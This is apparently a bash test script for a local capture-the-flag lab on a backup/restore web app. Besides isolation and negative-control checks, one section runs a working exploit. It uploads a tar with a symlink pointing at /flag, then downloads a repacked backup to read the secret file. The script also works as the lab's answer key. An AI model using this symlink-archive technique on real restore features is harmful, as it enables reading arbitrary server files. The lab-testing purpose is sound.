#!/usr/bin/env bash
set -euo pipefail

LEVEL_DIR="$(cd "$(dirname "$0")/.." && pwd)"
PORT="${LAB_PORT:-18324}"
BASE="http://127.0.0.1:$PORT"
PASS=0
FAIL=0

check() {
  local name="$1" expected="$2" actual="$3"
  if [ "$expected" = "$actual" ]; then
    PASS=$((PASS+1)); printf '[PASS] %s\n' "$name"
  else
    FAIL=$((FAIL+1)); printf '[FAIL] %s | expected: %s | actual: %s\n' "$name" "$expected" "$actual"
  fi
}
check_true() {
  local name="$1" actual="$2"
  if [ "$actual" = "1" ]; then
    PASS=$((PASS+1)); printf '[PASS] %s\n' "$name"
  else
    FAIL=$((FAIL+1)); printf '[FAIL] %s | expected: 1 | actual: 0\n' "$name"
  fi
}
has() { if grep -q -- "$2" <<<"$1"; then echo 1; else echo 0; fi; }
code_of() { tail -n 1 <<<"$1"; }
body_of() { sed '$d' <<<"$1"; }
tar_member() { python3 -c "import tarfile,sys; print(tarfile.open(sys.argv[1]).extractfile(sys.argv[2]).read().decode().strip())" "$1" "$2" 2>/dev/null || true; }
tar_names() { python3 -c "import tarfile,sys; print(' '.join(tarfile.open(sys.argv[1]).getnames()))" "$1" 2>/dev/null || true; }

cleanup() {
  printf '[*] cleanup: docker compose down -v\n'
  docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" down -v >/dev/null 2>&1 || true
}
trap cleanup EXIT

wait_ready() {
  local n=0
  until curl -sf "$BASE/healthz" >/dev/null 2>&1; do
    n=$((n+1))
    if [ "$n" -ge 60 ]; then
      printf '[FAIL] service not ready | expected: 200 | actual: timeout\n'
      exit 1
    fi
    sleep 1
  done
}

printf '[*] build and start level 24\n'
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" up -d --build >/dev/null
wait_ready

# ---------- A. service and isolation ----------
printf '[*] A. service and isolation\n'
HEALTH=$(curl -sS -w '\n%{http_code}' "$BASE/healthz")
check "healthz HTTP 200" "200" "$(code_of "$HEALTH")"
check_true "healthz status ok" "$(grep -q '"status".*"ok"' <<<"$(body_of "$HEALTH")" && echo 1 || echo 0)"
LOCAL_ADDR=$(ss -tln | grep ":$PORT " | awk '{print $4}' | head -1)
check "port bound only on loopback" "127.0.0.1:$PORT" "$LOCAL_ADDR"
PRIV=$(docker inspect quire-24 --format '{{.HostConfig.Privileged}}')
check "container not privileged" "false" "$PRIV"
MEM=$(docker inspect quire-24 --format '{{.HostConfig.Memory}}')
check_true "memory limit set" "$([ "$MEM" != "0" ] && echo 1 || echo 0)"
MOUNTS=$(docker inspect quire-24 --format '{{json .Mounts}}')
check_true "named data volume mounted" "$(has "$MOUNTS" '24-backup-restore_quire-24-data')"
check_true "no host path mounts" "$([ -z "$(grep -o '/home/\|/root/\|/etc/' <<<"$MOUNTS")" ] && echo 1 || echo 0)"

# ---------- B. pages and shell ----------
printf '[*] B. pages and shell\n'
for pg in "/" "/backup"; do
  R=$(curl -sS -w '\n%{http_code}' "$BASE$pg")
  check "page $pg HTTP 200" "200" "$(code_of "$R")"
done
HOME_HTML=$(curl -sS "$BASE/")
check_true "sidebar rendered" "$(has "$HOME_HTML" 'qd-sidebar')"
check_true "seed document visible" "$(has "$HOME_HTML" '发布说明')"
BACKUP_HTML=$(curl -sS "$BASE/backup")
check_true "backup form present" "$(has "$BACKUP_HTML" 'restore-form')"
check_true "shared stylesheet served" "$(has "$(curl -sS "$BASE/static/quire.css")" '.qd-sidebar')"
check_true "shared script served" "$(has "$(curl -sS "$BASE/static/quire.js")" 'window.qd')"
LEAK=0
for pg in "/" "/backup" "/healthz" "/static/quire.css" "/static/quire.js"; do
  B=$(curl -sS "$BASE$pg")
  if grep -qiE 'symlink|CVE-|vulnerability|exploit|bypass|traversal|flag\{|/flag' <<<"$B"; then LEAK=1; fi
done
check "no spoiler keywords on pages/assets" "0" "$LEAK"

# ---------- C. normal backup ----------
printf '[*] C. normal backup\n'
TMPDIR=$(mktemp -d)
R=$(curl -sS -w '\n%{http_code}' -X POST "$BASE/api/backup")
check "backup HTTP 200" "200" "$(code_of "$R")"
check_true "backup name returned" "$(has "$(body_of "$R")" 'backup-')"
check_true "backup size positive" "$([ "$(grep -oE '"size": *[0-9]+' <<<"$(body_of "$R")" | grep -oE '[0-9]+')" -gt 0 ] && echo 1 || echo 0)"
sleep 1
HOME2=$(curl -sS "$BASE/")
check_true "backup listed on index" "$(has "$HOME2" 'backup-')"
BID=$(grep -oE '/download/[0-9]+' <<<"$HOME2" | head -1 | cut -d/ -f3)
DL=$(curl -sS -w '\n%{http_code}' "$BASE/download/$BID" -o "$TMPDIR/b1.tar")
check "backup download HTTP 200" "200" "$(code_of "$DL")"
check "downloaded file is valid tar" "1" "$([ -n "$(tar_names "$TMPDIR/b1.tar")" ] && echo 1 || echo 0)"
check_true "backup contains seed docs" "$(has "$(tar_names "$TMPDIR/b1.tar")" 'seed/')"

# ---------- D. boundary and negative controls ----------
printf '[*] D. boundary and negative controls\n'
python3 - "$TMPDIR" <<'PY'
import sys, tarfile, io
d = sys.argv[1]
with tarfile.open(d + '/normal.tar', 'w') as tf:
    data = b'# restored doc\n'
    i = tarfile.TarInfo(name='docs/restored.md'); i.size = len(data)
    tf.addfile(i, io.BytesIO(data))
with tarfile.open(d + '/empty.tar', 'w') as tf:
    pass
with tarfile.open(d + '/dangling.tar', 'w') as tf:
    i = tarfile.TarInfo(name='docs/dangling.md'); i.type = tarfile.SYMTYPE; i.linkname = '/nonexistent-xyz'
    tf.addfile(i)
open(d + '/bad.tar', 'wb').write(b'not a tar')
PY
R=$(curl -sS -w '\n%{http_code}' -X POST "$BASE/api/restore")
check "missing file field HTTP 400" "400" "$(code_of "$R")"
check_true "missing file error is neutral" "$(has "$(body_of "$R")" '请选择备份文件')"
R=$(curl -sS -w '\n%{http_code}' -F "backup=@$TMPDIR/bad.tar" "$BASE/api/restore")
check "corrupt tar HTTP 400" "400" "$(code_of "$R")"
check_true "corrupt tar error is neutral" "$(has "$(body_of "$R")" '文件损坏或不是有效的 tar 归档')"
R=$(curl -sS -w '\n%{http_code}' -F "backup=@$TMPDIR/normal.tar;filename=normal.tar.gz" "$BASE/api/restore")
check "wrong extension HTTP 400" "400" "$(code_of "$R")"
check_true "wrong extension error is neutral" "$(has "$(body_of "$R")" '仅支持 .tar 格式的备份文件')"
R=$(curl -sS -w '\n%{http_code}' -F "backup=@$TMPDIR/empty.tar" "$BASE/api/restore")
check "empty tar accepted" "200" "$(code_of "$R")"
check_true "empty tar restores zero files" "$(grep -qE '"restored"\s*:\s*\[\]' <<<"$(body_of "$R")" && echo 1 || echo 0)"
R=$(curl -sS -w '\n%{http_code}' -F "backup=@$TMPDIR/normal.tar" "$BASE/api/restore")
check "normal tar accepted" "200" "$(code_of "$R")"
check_true "restored doc registered" "$(has "$(body_of "$R")" 'docs/restored.md')"
sleep 1
check_true "restored doc on index" "$(has "$(curl -sS "$BASE/")" 'restored.md')"
R=$(curl -sS -w '\n%{http_code}' "$BASE/download/99999")
check "unknown backup id HTTP 404" "404" "$(code_of "$R")"
# negative: backup before any symlink restore must not contain flag
R=$(curl -sS -X POST "$BASE/api/backup")
sleep 1
BID2=$(grep -oE '/download/[0-9]+' <<<"$(curl -sS "$BASE/")" | head -1 | cut -d/ -f3)
curl -sS "$BASE/download/$BID2" -o "$TMPDIR/b2.tar"
check "clean backup has no flag" "0" "$(tar_names "$TMPDIR/b2.tar" >/dev/null && python3 -c "
import tarfile,sys
t=tarfile.open('$TMPDIR/b2.tar')
print(1 if any(b'flag{' in (t.extractfile(m).read() if m.isfile() else b'') for m in t.getmembers()) else 0)
" 2>/dev/null || echo 0)"
# dangling symlink: backup must succeed and skip the broken link
R=$(curl -sS -w '\n%{http_code}' -F "backup=@$TMPDIR/dangling.tar" "$BASE/api/restore")
check "dangling link restore accepted" "200" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' -X POST "$BASE/api/backup")
check "backup with dangling link still succeeds" "200" "$(code_of "$R")"

# ---------- E. exploit: symlink two-stage read ----------
printf '[*] E. exploit: preserved symlink dereferenced on repack\n'
python3 - "$TMPDIR" <<'PY'
import sys, tarfile
d = sys.argv[1]
with tarfile.open(d + '/evil.tar', 'w') as tf:
    i = tarfile.TarInfo(name='docs/leaked.md')
    i.type = tarfile.SYMTYPE
    i.linkname = '/flag'
    tf.addfile(i)
PY
R=$(curl -sS -w '\n%{http_code}' -F "backup=@$TMPDIR/evil.tar" "$BASE/api/restore")
check "symlink tar restore HTTP 200" "200" "$(code_of "$R")"
check_true "symlink member restored" "$(has "$(body_of "$R")" 'docs/leaked.md')"
sleep 1
check_true "leaked doc on index" "$(has "$(curl -sS "$BASE/")" 'leaked.md')"
LINK_TYPE=$(docker exec quire-24 stat -c '%F' /data/docs/leaked.md 2>/dev/null || true)
check "restored member is a real symlink" "symbolic link" "$LINK_TYPE"
R=$(curl -sS -X POST "$BASE/api/backup")
check_true "repack backup created" "$(has "$R" 'backup-')"
sleep 1
BID3=$(grep -oE '/download/[0-9]+' <<<"$(curl -sS "$BASE/")" | head -1 | cut -d/ -f3)
DL=$(curl -sS -w '\n%{http_code}' "$BASE/download/$BID3" -o "$TMPDIR/b3.tar")
check "repack backup download HTTP 200" "200" "$(code_of "$DL")"
LEAKED=$(tar_member "$TMPDIR/b3.tar" 'docs/leaked.md')
check "leaked content is the real flag" "${LAB_FLAG:-$(printf 'flag{local_%s}' "$(openssl rand -hex 16)")}" "$LEAKED"
CONTAINER_FLAG=$(docker exec quire-24 cat /flag 2>/dev/null || true)
check "flag read from container file" "$LEAKED" "$CONTAINER_FLAG"

# ---------- F. reset and retest ----------
printf '[*] F. reset and retest\n'
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" down -v >/dev/null
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" up -d >/dev/null
wait_ready
HOME3=$(curl -sS "$BASE/")
check_true "symlink gone after reset" "$([ -z "$(grep -o 'leaked.md' <<<"$HOME3")" ] && echo 1 || echo 0)"
check_true "seed document restored" "$(has "$HOME3" '发布说明')"
R=$(curl -sS -w '\n%{http_code}' -X POST "$BASE/api/backup")
check "backup after reset HTTP 200" "200" "$(code_of "$R")"
check "healthz after reset" "200" "$(code_of "$(curl -sS -w '\n%{http_code}' "$BASE/healthz")")"

rm -rf "$TMPDIR"
printf '\n========== summary ==========\n'
printf 'pass: %d, fail: %d\n' "$PASS" "$FAIL"
if [ "$FAIL" -gt 0 ]; then exit 1; fi
